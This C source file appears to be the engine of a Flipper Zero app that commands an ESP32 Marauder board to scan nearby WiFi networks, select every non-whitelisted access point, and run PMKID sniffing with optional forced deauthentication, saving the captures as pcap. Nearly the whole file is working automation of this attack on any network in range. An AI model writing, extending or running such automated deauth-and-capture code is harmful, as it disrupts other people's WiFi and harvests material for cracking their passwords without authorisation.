#include "../auto_pcap_i.h"
#include "auto_pcap_engine.h"
#include "auto_pcap_parser.h"
#include <string.h>
#include <stdio.h>
#include <stdlib.h>

#define SELECT_CHUNK 16 // indices per "select -a" command (stays well under Marauder's line buffer)

struct AutoPcapEngine {
    AutoPcapApp* app;
    FuriThread* thread;
    volatile bool running;
    AutoPcapSettings settings; // snapshot
    AutoPcapWhitelist wl; // snapshot (POD copy)
};

// Interruptible sleep: returns false if a stop was requested mid-wait.
static bool engine_sleep(AutoPcapEngine* e, uint32_t ms) {
    const uint32_t step = 100;
    for(uint32_t elapsed = 0; elapsed < ms; elapsed += step) {
        if(!e->running) return false;
        furi_delay_ms(step);
    }
    return e->running;
}

static void tx(AutoPcapEngine* e, const char* s) {
    auto_pcap_uart_tx_str(e->app->uart, s);
}

static bool is_target(AutoPcapEngine* e, const AutoPcapApRecord* ap) {
    // 2.4GHz only hardware: ESP32 cannot touch channels > 14
    if(ap->channel < 1 || ap->channel > 14) return false;
    // hidden / empty SSID
    if(ap->ssid[0] == '\0') return e->settings.attack_hidden;
    // rssi gate (min_rssi == -100 disables)
    if(e->settings.min_rssi > -100 && ap->rssi != 0 && ap->rssi < e->settings.min_rssi) {
        return false;
    }
    // whitelist (protected)
    if(auto_pcap_whitelist_match(&e->wl, ap->ssid)) return false;
    return true;
}

static void select_targets(AutoPcapEngine* e, AutoPcapApRecord* aps, int n, int* target_idx, int tcount) {
    UNUSED(aps);
    UNUSED(n);
    char cmd[256];
    int i = 0;
    while(i < tcount && e->running) {
        int len = snprintf(cmd, sizeof(cmd), "select -a ");
        int in_chunk = 0;
        while(i < tcount && in_chunk < SELECT_CHUNK) {
            // Marauder tokenizes the command line on SPACES, then reads only the
            // single token after "-a" and splits THAT on commas. So the index
            // list must be comma-joined with NO spaces ("0,1,2"), else only the
            // first index registers and "-l" ends up with an empty selection
            // ("You don't have any targets selected...") -> zero captures.
            if(in_chunk > 0) len += snprintf(cmd + len, sizeof(cmd) - len, ",");
            len += snprintf(cmd + len, sizeof(cmd) - len, "%d", target_idx[i]);
            i++;
            in_chunk++;
        }
        len += snprintf(cmd + len, sizeof(cmd) - len, "\n");
        tx(e, cmd);
        furi_delay_ms(150);
    }
}

static int32_t engine_thread(void* context) {
    AutoPcapEngine* e = context;
    AutoPcapApp* app = e->app;

    AutoPcapApRecord* aps = malloc(sizeof(AutoPcapApRecord) * AUTOPCAP_AP_MAX);
    int* target_idx = malloc(sizeof(int) * AUTOPCAP_AP_MAX);
    char* rxbuf = malloc(AUTOPCAP_RX_ACCUM_SIZE + 1);

    if(!aps || !target_idx || !rxbuf) {
        auto_pcap_console_append(app, "ERROR: out of memory, aborting.\n");
        e->running = false;
        free(aps);
        free(target_idx);
        free(rxbuf);
        return 0;
    }

    auto_pcap_console_clear(app);
    auto_pcap_console_printf(
        app,
        "Auto-PCAP armed\nscan %lus  dwell %lus\nforce_deauth %s  pcap %s\n",
        (unsigned long)e->settings.scan_secs,
        (unsigned long)e->settings.dwell_secs,
        e->settings.force_deauth ? "ON" : "off",
        e->settings.save_pcap ? "ON" : "off");
    auto_pcap_console_printf(app, "protected SSIDs: %d\n", auto_pcap_whitelist_count(&e->wl));

    // SavePCAP on the board gates BOTH the SD sink and the -serial sink: if it's
    // off, "sniffpmkid -serial" streams nothing and we never see a [BUF/BEGIN].
    // It defaults on but persists, so a board that was toggled off stays off.
    // Self-enable here so capture never silently depends on board state.
    if(e->settings.save_pcap) {
        tx(e, "stopscan\n"); // "settings" only applies while not scanning
        furi_delay_ms(200);
        tx(e, "settings -s SavePCAP enable\n");
        furi_delay_ms(300);
        auto_pcap_console_append(app, "SavePCAP -> enable\n");
    }

    uint32_t round = 0;
    while(e->running) {
        if(e->settings.max_rounds != 0 && round >= e->settings.max_rounds) {
            auto_pcap_console_append(app, "Reached round limit. Done.\n");
            break;
        }
        round++;

        // ---- SCAN ----
        // This Marauder build uses "scanall" (it has no "scanap").
        auto_pcap_console_printf(app, "\n[Round %lu] scanning %lus...\n", (unsigned long)round,
                              (unsigned long)e->settings.scan_secs);
        tx(e, "stopscan\n");
        furi_delay_ms(300);
        tx(e, "clearlist -a\n");
        furi_delay_ms(300);
        auto_pcap_rx_accum_clear(app); // DEBUG capture
        tx(e, "scanall\n");
        if(!engine_sleep(e, e->settings.scan_secs * 1000)) break;
        tx(e, "stopscan\n");
        furi_delay_ms(500);

        // ---- LIST ----
        // Guarantee the router is in text mode and the accumulator holds ONLY
        // the list output: scanall streams a lot, and rx_accum is bounded, so a
        // pre-scan clear would let scan chatter crowd the list off the front.
        auto_pcap_uart_force_text_mode(app->uart);
        auto_pcap_rx_accum_clear(app);
        tx(e, "list -a\n");
        if(!engine_sleep(e, 2200)) break; // let the full list stream in
        auto_pcap_rx_accum_snapshot(app, rxbuf, AUTOPCAP_RX_ACCUM_SIZE + 1);
        int n = auto_pcap_parse_ap_list(rxbuf, aps, AUTOPCAP_AP_MAX);

        // ---- FILTER ----
        int tcount = 0;
        int protected_count = 0;
        for(int i = 0; i < n; i++) {
            if(is_target(e, &aps[i])) {
                target_idx[tcount++] = aps[i].index;
            } else {
                protected_count++;
            }
        }
        auto_pcap_console_printf(
            app, "found %d APs -> %d targets, %d spared\n", n, tcount, protected_count);
        auto_pcap_console_printf(
            app, "[%s: %lu captures]\n", app->session_name,
            (unsigned long)app->session_pcap_count);

        if(n == 0) {
            auto_pcap_console_append(app, "(no APs seen; rescanning)\n");
            if(!engine_sleep(e, 1500)) break;
            continue;
        }
        if(tcount == 0) {
            auto_pcap_console_append(app, "(all seen APs whitelisted/filtered)\n");
            if(!engine_sleep(e, 2000)) break;
            continue;
        }

        // ---- SELECT non-whitelisted ----
        select_targets(e, aps, n, target_idx, tcount);
        furi_delay_ms(200);

        // ---- distinct target channels ----
        int channels[14];
        int chan_count = 0;
        for(int i = 0; i < tcount; i++) {
            // find the ap record for this index to read its channel
            int ch = 0;
            for(int j = 0; j < n; j++) {
                if(aps[j].index == target_idx[i]) {
                    ch = aps[j].channel;
                    break;
                }
            }
            if(ch < 1 || ch > 14) continue;
            bool seen = false;
            for(int k = 0; k < chan_count; k++) {
                if(channels[k] == ch) {
                    seen = true;
                    break;
                }
            }
            if(!seen && chan_count < 14) channels[chan_count++] = ch;
        }

        // ---- DEAUTH + CAPTURE (targeted, whitelist-aware) ----
        // ONE "sniffpmkid -l" run captures across every selected (non-whitelisted)
        // AP; the firmware covers their channels for us. Do NOT add "-c": pinning
        // a channel would silently drop every selected AP that isn't on it, which
        // is what the old per-channel loop did. "-l" needs the non-empty selection
        // made just above (see select_targets comma-format note). Window scales
        // with the number of distinct target channels so -l has time to cover them.
        uint32_t cap_ms =
            e->settings.dwell_secs * 1000u * (chan_count > 0 ? (uint32_t)chan_count : 1u);
        if(cap_ms > 180000u) cap_ms = 180000u; // hard cap so one round can't run away
        char cmd[64];
        snprintf(
            cmd, sizeof(cmd), "sniffpmkid%s -l%s\n",
            e->settings.force_deauth ? " -d" : "",
            e->settings.save_pcap ? " -serial" : "");
        auto_pcap_console_printf(
            app, "%s: %d targets / %d ch, %lus\n",
            e->settings.force_deauth ? "deauth+capture" : "passive capture", tcount,
            chan_count, (unsigned long)(cap_ms / 1000));
        tx(e, cmd);
        bool ran = engine_sleep(e, cap_ms);
        tx(e, "stopscan\n");
        furi_delay_ms(ran ? 500 : 100);
        // Capture boundary: flush/count this capture and force the router back to
        // text. If the board never sent [BUF/CLOSE] (interrupted frame), this is
        // what keeps the pcap flag from wedging the next scan into the pcap stream
        // (0 APs + frozen counter otherwise).
        auto_pcap_close_pcap(app);
        auto_pcap_uart_force_text_mode(app->uart);
        if(!ran) break; // stop requested mid-capture
    }

    // clean shutdown
    tx(e, "stopscan\n");
    furi_delay_ms(200);
    auto_pcap_close_pcap(app);
    auto_pcap_uart_force_text_mode(app->uart);
    auto_pcap_console_append(app, "\nStopped.\n");

    free(aps);
    free(target_idx);
    free(rxbuf);
    return 0;
}

AutoPcapEngine* auto_pcap_engine_alloc(AutoPcapApp* app) {
    AutoPcapEngine* e = malloc(sizeof(AutoPcapEngine));
    memset(e, 0, sizeof(AutoPcapEngine));
    e->app = app;
    e->running = false;
    e->thread = furi_thread_alloc();
    furi_thread_set_name(e->thread, "AutoPcapEngine");
    furi_thread_set_stack_size(e->thread, 4096);
    furi_thread_set_context(e->thread, e);
    furi_thread_set_callback(e->thread, engine_thread);
    return e;
}

void auto_pcap_engine_free(AutoPcapEngine* e) {
    if(!e) return;
    auto_pcap_engine_stop(e);
    furi_thread_free(e->thread);
    free(e);
}

void auto_pcap_engine_start(AutoPcapEngine* e) {
    if(e->running) return;
    // snapshot settings + whitelist so UI edits mid-run can't race the worker
    e->settings = e->app->settings;
    memcpy(&e->wl, e->app->whitelist, sizeof(AutoPcapWhitelist));
    e->running = true;
    furi_thread_start(e->thread);
}

void auto_pcap_engine_stop(AutoPcapEngine* e) {
    if(!e->running) return;
    e->running = false;
    furi_thread_join(e->thread);
}

bool auto_pcap_engine_is_running(AutoPcapEngine* e) {
    return e && e->running;
}
